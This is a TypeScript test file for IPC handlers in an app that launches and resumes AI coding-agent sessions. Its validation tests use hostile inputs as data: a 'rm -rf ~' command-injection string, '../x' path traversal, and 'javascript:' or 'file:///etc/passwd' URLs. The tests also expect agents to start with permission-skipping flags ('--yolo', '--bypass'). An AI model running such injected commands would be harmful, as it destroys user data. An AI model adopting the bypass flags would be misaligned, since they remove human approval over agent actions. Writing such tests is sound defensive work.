    const off = base([rec(ID, { title: 'Auth' })], undefined, () => false);
    await off.h.branchSession(ID);
    expect(off.openCommand.mock.calls[0]?.[0]).toMatch(
      /^cd '[^']+' && NEXUS_LAUNCH=[0-9a-f]{16} NEXUS_PREVIOUS_SESSION=/,
    );
  });

  it('opens a branch pinned to now, with no handover and no close offer', async () => {
    const { h, openCommand } = base([rec(ID, { title: 'Auth' })]);
    expect(await h.branchSession(ID)).toBe('opened');
    const command = openCommand.mock.calls[0]?.[0] ?? '';
    expect(command).toContain('NEXUS_LINK_KIND=branch');
    expect(command).toContain("NEXUS_SESSION_TITLE='Auth (branch 1)'");
    expect(command).toContain('--before 2026-11-30T03:40:00.000Z');
  });

  it('can branch the same session again and again', async () => {
    const { h, openCommand } = base([rec(ID)]);
    await h.branchSession(ID);
    await h.branchSession(ID);
    expect(openCommand).toHaveBeenCalledTimes(2);
  });

  it.each(['../x', 42, 'unknown', 'proc-cortex-9'])('branchSession(%j) → invalid', async (id) => {
    const { h, openCommand } = base([rec('proc-cortex-9')]);
    expect(await h.branchSession(id)).toBe('invalid');
    expect(openCommand).not.toHaveBeenCalled();
  });
});

describe('newSession', () => {
  const make = (
    openCommand = vi.fn(async (_c: string): Promise<'opened' | 'denied' | 'error'> => 'opened'),
  ) => ({
    openCommand,
    h: createIpcHandlers({
      record: () => undefined,
      focus: vi.fn(async () => 'ok' as const),
      dismiss: vi.fn(),
      settings: vi.fn(() => ({ keepOnTop: false, notifyDetails: false, firstRun: false })),
      setSetting: vi.fn(),
      openCommand,
    }),
  });

  it('starts Copilot in ~/.copilot with --yolo and Cortex in ~/.snowflake/cortex with --bypass', async () => {
    const { h, openCommand } = make();
    expect(await h.newSession('copilot')).toBe('opened');
    expect(await h.newSession('cortex')).toBe('opened');
    expect(openCommand.mock.calls.map((c) => c[0])).toEqual([
      'cd ~/.copilot && copilot --yolo',
      'cd ~/.snowflake/cortex && cortex --bypass',
    ]);
  });

  it.each(['bash', 'cortex; rm -rf ~', '', 42, null])('newSession(%j) → invalid', async (agent) => {
    const { h, openCommand } = make();
    expect(await h.newSession(agent)).toBe('invalid');
    expect(openCommand).not.toHaveBeenCalled();
  });

  it('passes a Terminal permission denial through', async () => {
    const { h } = make(vi.fn(async () => 'denied' as const));
    expect(await h.newSession('cortex')).toBe('denied');
  });
});

describe('listDocs / openDoc', () => {
  it('lists docs for known sessions only and validates open requests', async () => {
    const records = [rec('a')];
    const listDocs = vi.fn(async () => []);
    const openDoc = vi.fn(async () => 'opened' as const);
    const h = createIpcHandlers({
      record: (id) => records.find((r) => r.sessionId === id),
      focus: vi.fn(async () => 'ok' as const),
      dismiss: vi.fn(),
      settings: vi.fn(() => ({ keepOnTop: false, notifyDetails: false, firstRun: false })),
      setSetting: vi.fn(),
      listDocs,
      openDoc,
    });
    expect(await h.listDocs('unknown')).toEqual([]);
    expect(await h.listDocs('../x')).toEqual([]);
    await h.listDocs('a');
    expect(listDocs).toHaveBeenCalledTimes(1);
    expect(await h.openDoc('a', 42)).toBe('invalid');
    expect(await h.openDoc('../x', '/p.md')).toBe('invalid');
    expect(await h.openDoc('a', '/p.md')).toBe('opened');
    expect(openDoc).toHaveBeenCalledWith('a', '/p.md');
  });
});

describe('brief handlers', () => {
  const deps: IpcDeps = {
    record: () => undefined,
    focus: vi.fn(async () => 'ok' as const),
    dismiss: vi.fn(),
    settings: vi.fn(() => ({ keepOnTop: false, notifyDetails: false, firstRun: false })),
    setSetting: vi.fn(),
  };
  it('AC15: getBrief returns what main read, or nothing without a reader', async () => {
    const push = { brief: null, state: 'missing' as const, provider: null };
    expect(await createIpcHandlers({ ...deps, readBrief: async () => push }).getBrief()).toBe(push);
    expect(await createIpcHandlers(deps).getBrief()).toEqual(push);
  });

  it('AC17: runBrief takes no arguments from the renderer and reports the kickstart result', async () => {
    const runBrief = vi.fn(async () => 'not-installed' as const);
    expect(await createIpcHandlers({ ...deps, runBrief }).runBrief()).toBe('not-installed');
    expect(runBrief).toHaveBeenCalledWith();
    expect(await createIpcHandlers(deps).runBrief()).toBe('error');
  });

  it.each(['openai', '', 'CORTEX', 1, null, undefined, {}, ['none']])(
    'AC18: setBriefProvider(%j) → invalid, nothing written',
    async (value) => {
      const setProvider = vi.fn(async () => 'saved' as const);
      const h = createIpcHandlers({ ...deps, setProvider });
      expect(await h.setBriefProvider(value)).toBe('invalid');
      expect(setProvider).not.toHaveBeenCalled();
    },
  );

  it('AC18: setBriefProvider passes a known provider through', async () => {
    const setProvider = vi.fn(async () => 'saved' as const);
    const h = createIpcHandlers({ ...deps, setProvider });
    expect(await h.setBriefProvider('copilot')).toBe('saved');
    expect(setProvider).toHaveBeenCalledWith('copilot');
    expect(await createIpcHandlers(deps).setBriefProvider('none')).toBe('invalid');
  });
  it('AC63: deferBriefItem passes a valid id, mode and sig through to main', async () => {
    const setDeferral = vi.fn(async () => 'saved' as const);
    const h = createIpcHandlers({ ...deps, setDeferral });
    expect(await h.deferBriefItem('pr:nexus#12', 'change', 'abc123def456')).toBe('saved');
    expect(await h.deferBriefItem('ticket:MCS27-3', 'week', 'not a sig')).toBe('saved');
    expect(setDeferral.mock.calls).toEqual([
      ['pr:nexus#12', 'change', 'abc123def456'],
      ['ticket:MCS27-3', 'week', null],
    ]);
    expect(await createIpcHandlers(deps).deferBriefItem('pr:a#1', 'forever', null)).toBe('invalid');
  });

  it.each([
    ['job:x', 'forever', null],
    ['pr:a\nb', 'week', null],
    [{}, 'forever', null],
    ['pr:a#1', 'snooze', null],
    ['pr:a#1', 'change', undefined],
    ['pr:a#1', 'change', 'ZZZZZZ'],
  ])('AC63: deferBriefItem(%j, %j, %j) → invalid, nothing written', async (id, mode, sig) => {
    const setDeferral = vi.fn(async () => 'saved' as const);
    expect(await createIpcHandlers({ ...deps, setDeferral }).deferBriefItem(id, mode, sig)).toBe(
      'invalid',
    );
    expect(setDeferral).not.toHaveBeenCalled();
  });

  it('AC63: undeferBriefItem validates the id', async () => {
    const clearDeferral = vi.fn(async () => 'saved' as const);
    const h = createIpcHandlers({ ...deps, clearDeferral });
    expect(await h.undeferBriefItem('pr:nexus#12')).toBe('saved');
    expect(await h.undeferBriefItem('../x')).toBe('invalid');
    expect(clearDeferral.mock.calls).toEqual([['pr:nexus#12']]);
    expect(await createIpcHandlers(deps).undeferBriefItem('pr:a#1')).toBe('invalid');
  });

  it('AC64: Defer reaches only the deferral writer, never openExternal', async () => {
    const openExternal = vi.fn(async () => {});
    const setDeferral = vi.fn(async () => 'saved' as const);
    await createIpcHandlers({ ...deps, openExternal, setDeferral }).deferBriefItem(
      'pr:nexus#12',
      'forever',
      null,
    );
    expect(openExternal).not.toHaveBeenCalled();
  });

  it.each([
    'https://github.com/acme/nexus/pull/12',
    'https://zespri.atlassian.net/browse/MCS27-118',
  ])('AC64: openBriefUrl(%s) opens it in the browser', async (url) => {
    const openExternal = vi.fn(async () => {});
    expect(await createIpcHandlers({ ...deps, openExternal }).openBriefUrl(url)).toBe('opened');
    expect(openExternal).toHaveBeenCalledWith(url);
  });

  it.each([
    'javascript:alert(1)',
    'http://github.com/acme/nexus',
    'https://github.com.evil.com/acme',
    'file:///etc/passwd',
    'https://evil.atlassian.net.example.com/browse/MCS-1',
    42,
    undefined,
  ])('AC64: openBriefUrl(%j) → invalid, nothing opened', async (url) => {
    const openExternal = vi.fn(async () => {});
    expect(await createIpcHandlers({ ...deps, openExternal }).openBriefUrl(url)).toBe('invalid');
    expect(openExternal).not.toHaveBeenCalled();
  });

  it('AC64: a failing openExternal reports error; none wired is invalid', async () => {
    const openExternal = vi.fn(async () => {
      throw new Error('no browser');
    });
    const url = 'https://github.com/acme/nexus/pull/12';
    expect(await createIpcHandlers({ ...deps, openExternal }).openBriefUrl(url)).toBe('error');
    expect(await createIpcHandlers(deps).openBriefUrl(url)).toBe('invalid');
  });
});

describe('activateOverlord (AC71)', () => {
  const live = rec('o', { role: 'overlord', title: 'Overlord', tty: '/dev/ttys009' });
  const base = (over: Partial<IpcDeps> = {}): IpcDeps => ({
    record: () => undefined,
    focus: vi.fn(async () => 'ok' as const),
    dismiss: vi.fn(),
    settings: vi.fn(() => ({ keepOnTop: false, notifyDetails: false, firstRun: false })),
    setSetting: vi.fn(),
    openCommand: vi.fn(async () => 'opened' as const),
    claimOverlordLaunch: vi.fn(async () => 'c0ffee1234'),
    overlordCommand: (code: string) =>
      `cd ~ && NEXUS_ROLE=overlord:${code} ~/.ai/harness/bin/overlord -- 'p'`,
    ...over,
  });

  it('AC71: no live Overlord → opens the exact command and reports the result', async () => {
    const deps = base({ liveOverlord: () => undefined });
    expect(await createIpcHandlers(deps).activateOverlord()).toBe('opened');
    expect(deps.openCommand).toHaveBeenCalledWith(
      "cd ~ && NEXUS_ROLE=overlord:c0ffee1234 ~/.ai/harness/bin/overlord -- 'p'",
    );
    expect(deps.focus).not.toHaveBeenCalled();
  });

  it('AC71: a denied Terminal is reported as denied', async () => {
    const deps = base({ openCommand: vi.fn(async () => 'denied' as const) });
    expect(await createIpcHandlers(deps).activateOverlord()).toBe('denied');
  });

  it('AC71: a live Overlord is focused instead of starting another', async () => {
    const deps = base({ liveOverlord: () => live });
    expect(await createIpcHandlers(deps).activateOverlord()).toBe('focused');
    expect(deps.focus).toHaveBeenCalledWith('/dev/ttys009');
    expect(deps.openCommand).not.toHaveBeenCalled();
  });

  it('AC71: Terminal refusing the focus is reported, and nothing new starts', async () => {
    const deps = base({ liveOverlord: () => live, focus: vi.fn(async () => 'denied' as const) });
    expect(await createIpcHandlers(deps).activateOverlord()).toBe('denied');
    expect(deps.openCommand).not.toHaveBeenCalled();
  });

  // QA-002: a record that looks live but can't be focused (the terminal is gone) must not block Activate forever
  it('AC71: a live-looking Overlord that cannot be focused gets a fresh launch', async () => {
    const deps = base({ liveOverlord: () => live, focus: vi.fn(async () => 'not-found' as const) });
    expect(await createIpcHandlers(deps).activateOverlord()).toBe('opened');
    expect(deps.openCommand).toHaveBeenCalledTimes(1);
  });

  // QA-002: a second click before the first Overlord's hook has run must not open another one
  it('AC71: a launch already in progress opens nothing', async () => {
    const deps = base({
      liveOverlord: () => undefined,
      claimOverlordLaunch: vi.fn(async () => null),
    });
    expect(await createIpcHandlers(deps).activateOverlord()).toBe('pending');
    expect(deps.openCommand).not.toHaveBeenCalled();
  });

  it('AC71: a record without a tty is not reused', async () => {
    const deps = base({ liveOverlord: () => ({ ...live, tty: '' }) });
    expect(await createIpcHandlers(deps).activateOverlord()).toBe('opened');
    expect(deps.focus).not.toHaveBeenCalled();
  });

  it('AC71: without an opener nothing runs', async () => {
    const { openCommand: _unused, ...noOpener } = base();
    expect(await createIpcHandlers(noOpener).activateOverlord()).toBe('error');
  });
});

describe('newSession: opens in the embedded tmux terminal', () => {
  const deps = (): IpcDeps => ({
    record: () => undefined,
    focus: vi.fn(async () => 'ok' as const),
    dismiss: vi.fn(),
    settings: vi.fn(() => ({ keepOnTop: false, notifyDetails: false, firstRun: false })),
    setSetting: vi.fn(),
    openCommand: vi.fn(async () => 'opened' as const),
  });

  it('starts the owned session and never opens a Terminal window', async () => {
    const d = { ...deps(), startOwned: vi.fn(async () => 'opened' as const) };
    expect(await createIpcHandlers(d).newSession('copilot')).toBe('opened');
    expect(d.startOwned).toHaveBeenCalledWith('copilot');
    expect(d.openCommand).not.toHaveBeenCalled();
  });

  it('falls back to a Terminal window when tmux is unavailable', async () => {
    const d = { ...deps(), startOwned: vi.fn(async () => 'unavailable' as const) };
    expect(await createIpcHandlers(d).newSession('cortex')).toBe('opened');
    expect(d.openCommand).toHaveBeenCalledWith('cd ~/.snowflake/cortex && cortex --bypass');
  });

  it('a failed owned start is reported, not retried in Terminal', async () => {
    const d = { ...deps(), startOwned: vi.fn(async () => 'error' as const) };
    expect(await createIpcHandlers(d).newSession('copilot')).toBe('error');
    expect(d.openCommand).not.toHaveBeenCalled();
  });

  it('uses Terminal when there is no embedded terminal at all', async () => {
    const d = deps();
    expect(await createIpcHandlers(d).newSession('copilot')).toBe('opened');
    expect(d.openCommand).toHaveBeenCalledWith('cd ~/.copilot && copilot --yolo');
  });

  it.each(['zsh', '', null, 5])('rejects %j without starting anything', async (agent) => {
    const d = { ...deps(), startOwned: vi.fn(async () => 'opened' as const) };
    expect(await createIpcHandlers(d).newSession(agent)).toBe('invalid');
    expect(d.startOwned).not.toHaveBeenCalled();
    expect(d.openCommand).not.toHaveBeenCalled();
  });
});

describe('resume here: cards and saved sessions open in the embedded terminal', () => {
  type Resume = NonNullable<IpcDeps['resumeOwned']>;
  const setup = (records: SessionRecord[] = [], over: Partial<IpcDeps> = {}) => {
    const resumeOwned = vi.fn<Resume>(async () => 'opened');
    const focus = vi.fn<IpcDeps['focus']>(async () => 'ok');
    const deps = {
      record: vi.fn((id: string) => records.find((r) => r.sessionId === id)),
      focus,
      dismiss: vi.fn(),
      settings: vi.fn(() => ({ keepOnTop: false, notifyDetails: false, firstRun: false })),
      setSetting: vi.fn(),
      openCommand: vi.fn(async () => 'opened' as const),
      ledgerInfo: () => ({ agent: 'cortex', cwd: '/w' }),
      resumeOwned,
    } satisfies IpcDeps;
    return { deps, h: createIpcHandlers({ ...deps, ...over }) };
  };
  const goneRecord = rec('g', { tty: '', nexusSession: 'nx-0123abcd' });
  const ownedRoute = (r: SessionRecord) =>
    ({ kind: 'owned', session: r.nexusSession ?? '' }) as const;

  it('AC1: a live owned session is focused; nothing is spawned', async () => {
    const ownedFocus = vi.fn(async () => 'ok' as const);
    const { deps, h } = setup([rec('o', { nexusSession: 'nx-0123abcd' })], {
      routeOf: ownedRoute,
      ownedFocus,
    });
    expect(await h.openSession('o')).toBe('focused');
    expect(ownedFocus).toHaveBeenCalledWith('nx-0123abcd');
    expect(deps.resumeOwned).not.toHaveBeenCalled();
    expect(deps.openCommand).not.toHaveBeenCalled();
  });

  it('AC2: a gone session is resumed in the embedded terminal, not in a Terminal window', async () => {
    const { deps, h } = setup([goneRecord], { isGone: () => true });
    expect(await h.openSession('g')).toBe('reopened');
    expect(deps.resumeOwned).toHaveBeenCalledWith({ agent: 'cortex', cwd: '/w', id: 'g' });
    expect(deps.openCommand).not.toHaveBeenCalled();
    expect(deps.focus).not.toHaveBeenCalled();
  });

  it('AC2: an owned record whose tmux session is gone is resumed, not reported unknown', async () => {
    const { deps, h } = setup([rec('o', { nexusSession: 'nx-0123abcd' })], {
      routeOf: ownedRoute,
      ownedFocus: async () => 'not-found',
    });
    expect(await h.openSession('o')).toBe('reopened');
    expect(deps.resumeOwned).toHaveBeenCalledTimes(1);
  });

  it('AC2: clicking a gone card resumes it using the record’s own agent and folder', async () => {
    const { deps, h } = setup([rec('g', { agent: 'copilot', cwd: '/r', tty: '' })], {
      isGone: () => true,
      ledgerInfo: () => undefined,
    });
    expect(await h.focusSession('g')).toBe('ok');
    expect(deps.resumeOwned).toHaveBeenCalledWith({ agent: 'copilot', cwd: '/r', id: 'g' });
  });

  it('AC3: a session still open in a Terminal tab is never resumed; the tab is focused', async () => {
    const { deps, h } = setup([rec('a')]);
    expect(await h.openSession('a')).toBe('focused');
    expect(deps.resumeOwned).not.toHaveBeenCalled();
  });

  it('AC3: if that tab can’t be focused, resume is refused rather than run twice', async () => {
    const { deps, h } = setup([rec('a')]);
    deps.focus.mockResolvedValueOnce('not-found' as never);
    expect(await h.openSession('a')).toBe('running-elsewhere');
    expect(deps.resumeOwned).not.toHaveBeenCalled();
    expect(deps.openCommand).not.toHaveBeenCalled();
  });

  it('AC4: when liveness can’t be judged yet, nothing is resumed', async () => {
    const { deps, h } = setup([goneRecord], { isGone: () => true, canJudgeLiveness: () => false });
    expect(await h.openSession('g')).toBe('unknown-liveness');
    expect(deps.resumeOwned).not.toHaveBeenCalled();
    expect(deps.openCommand).not.toHaveBeenCalled();
  });

  it('AC6: a double click starts one resume; the second is told it is busy; the lock then frees', async () => {
    let release: (v: 'opened') => void = () => undefined;
    const resumeOwned = vi
      .fn<Resume>()
      .mockImplementationOnce(() => new Promise((resolve) => (release = resolve)))
      .mockResolvedValue('opened');
    const { h } = setup([goneRecord], { isGone: () => true, resumeOwned });
    const first = h.openSession('g');
    expect(await h.openSession('g')).toBe('busy');
    release('opened');
    expect(await first).toBe('reopened');
    expect(await h.openSession('g')).toBe('reopened');
    expect(resumeOwned).toHaveBeenCalledTimes(2);
  });

  it('AC6: the lock is shared by the card, Tree and Saved routes, and freed if a resume throws', async () => {
    const resumeOwned = vi.fn<Resume>().mockRejectedValueOnce(new Error('boom'));
    const saved = [
      { id: 'g', title: 't', agent: 'cortex', cwd: '/w', repo: 'w', command: '', savedAt: '' },
    ];
    const { h } = setup([goneRecord], {
      isGone: () => true,
      resumeOwned,
      listSaved: () => saved,
    });
    await expect(h.openSession('g')).rejects.toThrow('boom');
    resumeOwned.mockResolvedValue('opened');
    expect(await h.openSaved('g')).toBe('opened');
  });

  it('AC7: a resume that exits at once is reported as failed, with no Terminal fallback', async () => {
    const { deps, h } = setup([goneRecord], {
      isGone: () => true,
      resumeOwned: vi.fn<Resume>(async () => 'failed'),
    });
    expect(await h.openSession('g')).toBe('failed');
    expect(deps.openCommand).not.toHaveBeenCalled();
  });

  it('AC8/AC9: a bad id or agent never reaches the embedded terminal', async () => {
    const saved = [
      { id: 'b', title: 't', agent: 'bash', cwd: '/w', repo: 'w', command: '', savedAt: '' },
    ];
    const { deps, h } = setup([], {
      listSaved: () => saved,
      ledgerInfo: () => ({ agent: 'zsh', cwd: '/w' }),
    });
    expect(await h.openSaved('b')).toBe('invalid');
    expect(await h.openSession('whatever')).toBe('unknown');
    expect(await h.openSession('../x')).toBe('invalid');
    expect(deps.resumeOwned).not.toHaveBeenCalled();
  });

  it('AC10: with tmux unavailable, the existing Terminal resume is used', async () => {
    const { deps, h } = setup([goneRecord], {
      isGone: () => true,
      resumeOwned: vi.fn<Resume>(async () => 'unavailable'),
    });
    expect(await h.openSession('g')).toBe('reopened');
    expect(deps.openCommand).toHaveBeenCalledWith(`cd '/w' && cortex --resume 'g'`);
  });

  it('AC14: Saved sessions take the same route as cards', async () => {
    const saved = [
      { id: 'g', title: 't', agent: 'copilot', cwd: '/p', repo: 'p', command: '', savedAt: '' },
    ];
    const { deps, h } = setup([], { listSaved: () => saved });
    expect(await h.openSaved('g')).toBe('opened');
    expect(deps.resumeOwned).toHaveBeenCalledWith({ agent: 'copilot', cwd: '/p', id: 'g' });
    expect(deps.openCommand).not.toHaveBeenCalled();
  });

  it('AC14: Saved refusals use the same replies as cards', async () => {
    const saved = [
      { id: 'g', title: 't', agent: 'cortex', cwd: '/p', repo: 'p', command: '', savedAt: '' },
    ];
    const { h } = setup([], { listSaved: () => saved, canJudgeLiveness: () => false });
    expect(await h.openSaved('g')).toBe('unknown-liveness');
  });

  it('AC2: a card whose record was reaped still resumes from Nexus’s ledger', async () => {
    const { deps, h } = setup([], { ledgerInfo: () => ({ agent: 'copilot', cwd: '/led' }) });
    expect(await h.focusSession('reaped')).toBe('ok');
    expect(deps.resumeOwned).toHaveBeenCalledWith({ agent: 'copilot', cwd: '/led', id: 'reaped' });
  });

  it('AC2: no record and no ledger entry stays invalid', async () => {
    const { deps, h } = setup([], { ledgerInfo: () => undefined });
    expect(await h.focusSession('nobody')).toBe('invalid');
    expect(deps.resumeOwned).not.toHaveBeenCalled();
  });

  describe('AC5: Start fresh on a dead card', () => {
    type Fresh = NonNullable<IpcDeps['startFreshOwned']>;
    const fresh = () => vi.fn<Fresh>(async () => 'opened');

    it('starts a new session of the same agent in the same folder, with no permission-skipping flag', async () => {
      const startFreshOwned = fresh();
      const { deps, h } = setup([rec('g', { agent: 'copilot', cwd: '/r' })], { startFreshOwned });
      expect(await h.startFresh('g')).toBe('opened');
      expect(startFreshOwned).toHaveBeenCalledWith({ agent: 'copilot', cwd: '/r' });
      expect(deps.openCommand).not.toHaveBeenCalled();
    });

    it('falls back to a Terminal window running the bare agent when tmux is unavailable', async () => {
      const startFreshOwned = vi.fn<Fresh>(async () => 'unavailable');
      const { deps, h } = setup([], { startFreshOwned });
      expect(await h.startFresh('g')).toBe('opened');
      expect(deps.openCommand).toHaveBeenCalledWith(`cd '/w' && cortex`);
    });

    it('refuses hostile ids, unknown sessions and unknown agents', async () => {
      const startFreshOwned = fresh();
      const { deps, h } = setup([rec('b', { agent: 'bash' })], {
        startFreshOwned,
        ledgerInfo: () => undefined,
      });
      expect(await h.startFresh('../x')).toBe('invalid');
      expect(await h.startFresh('nope')).toBe('invalid');
      expect(await h.startFresh('b')).toBe('invalid');
      expect(startFreshOwned).not.toHaveBeenCalled();
      expect(deps.openCommand).not.toHaveBeenCalled();
    });
  });

  describe('AC12: dismissing a gone card removes only Nexus’s own record', () => {
    it('removes the record file for a gone session', async () => {
      const removeRecord = vi.fn(async (_id: string) => undefined);
      const { deps, h } = setup([goneRecord], { isGone: () => true, removeRecord });
      expect(await h.closeSession('g')).toBe('hidden');
      expect(removeRecord).toHaveBeenCalledWith('g');
      expect(deps.dismiss).toHaveBeenCalled();
    });

    it('never removes the record of a session that is still running', async () => {
      const removeRecord = vi.fn(async (_id: string) => undefined);
      const { h } = setup([rec('a', { tty: '' })], { isGone: () => false, removeRecord });
      await h.closeSession('a');
      expect(removeRecord).not.toHaveBeenCalled();
    });

    it('a failing removal still hides the card', async () => {
      const removeRecord = vi.fn(async () => {
        throw new Error('EACCES');
      });
      const { deps, h } = setup([goneRecord], { isGone: () => true, removeRecord });
      expect(await h.closeSession('g')).toBe('hidden');
      expect(deps.dismiss).toHaveBeenCalled();
    });
  });
});
